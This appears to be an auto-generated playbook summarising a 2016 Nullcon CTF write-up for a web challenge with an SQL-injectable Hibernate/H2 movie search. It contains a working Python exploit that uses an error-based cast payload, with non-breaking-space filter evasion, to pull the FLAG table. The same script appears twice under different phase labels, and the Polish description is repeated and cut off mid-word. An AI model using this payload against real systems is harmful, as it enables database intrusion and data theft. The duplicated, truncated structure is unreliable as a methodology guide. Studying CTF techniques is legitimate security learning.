# web 5

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A7F3550EF189E82B`
> Repository: p4-team/ctf
> Original path: 2016-01-29-nullcon/web_5/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-29-nullcon/web_5/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016 01 29 Nullcon
**Difficulty:** 

## Description

HQLol (Web, 500p) Plenty of hacker movies. But table FLAG isn't mapped by HQL and you aren't an DB administrator. Anyway, good luck! PL ENG W zadaniu dostajemy stronę napisaną w gradle która pozwala przeglądać listę filmów o hackerach oraz wyszukiwać filmy. Ta ostatnia opcja jest wyjatkowo ciekawa ponieważ od razu widać, że wyszukiwarka jest podatna na SQL Injection, a dodatkowo wypisuje logi błędu oraz stacktrace. Zapytania do bazy wykonywane są poprzez Hibernate, a baza to H2. Użycie Hibernate oraz HQL wyklucza możliwość wykonania union select, niemniej cały czas możemy wykonywać podzapytania. Ponieważ widzimy logi błędów, możemy w warunku where wykonywać niepoprawne rzutowania (np. stringa na inta) i w ten sposób odczytywać wartości. Dodatkowo jak wynika z treści zadania tabela z flagą nie jest zmapowana przez Hibernate, więc jakakolwiek próba wykonania zapytania dla tabeli flag skońc

## Concept

HQLol (Web, 500p) Plenty of hacker movies. But table FLAG isn't mapped by HQL and you aren't an DB administrator. Anyway, good luck! PL ENG W zadaniu dostajemy stronę napisaną w gradle która pozwala przeglądać listę filmów o hackerach oraz wyszukiwać filmy. Ta ostatnia opcja jest wyjatkowo ciekawa ponieważ od razu widać, że wyszukiwarka jest podatna na SQL Injection, a dodatkowo wypisuje logi błędu oraz stacktrace. Zapytania do bazy wykonywane są poprzez Hibernate, a baza to H2. Użycie Hibernate oraz HQL wyklucza możliwość wykonania union select, niemniej cały czas możemy wykonywać podzapytania. Ponieważ widzimy logi błędów, możemy w warunku where wykonywać niepoprawne rzutowania (np. stringa na inta) i w ten sposób odczytywać wartości. Dodatkowo jak wynika z treści zadania tabela z flagą nie jest zmapowana przez Hibernate, więc jakakolwiek próba wykonania zapytania dla tabeli flag skońc

## Objective

Reproduce the documented solution for web 5 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import requests
from bs4 import BeautifulSoup

val = u'\u00A0'

payload = u"' and (cast(concat('->', (selectXflagXfromXflagXlimitX1)) as int))=0 or ''='"
quoted = requests.utils.quote(payload)
quoted = quoted.replace('X', val)
response = requests.get('http://{target_ip}:8080/movie/search?query=' + quoted)
soup = BeautifulSoup(response.text)
x = soup.find('dl', class_='error-details')
if x:
    print x
else:
    print response.text
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import requests
from bs4 import BeautifulSoup

val = u'\u00A0'

payload = u"' and (cast(concat('->', (selectXflagXfromXflagXlimitX1)) as int))=0 or ''='"
quoted = requests.utils.quote(payload)
quoted = quoted.replace('X', val)
response = requests.get('http://{target_ip}:8080/movie/search?query=' + quoted)
soup = BeautifulSoup(response.text)
x = soup.find('dl', class_='error-details')
if x:
    print x
else:
    print response.text
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-01-29-nullcon/web_5/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-29-nullcon/web_5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
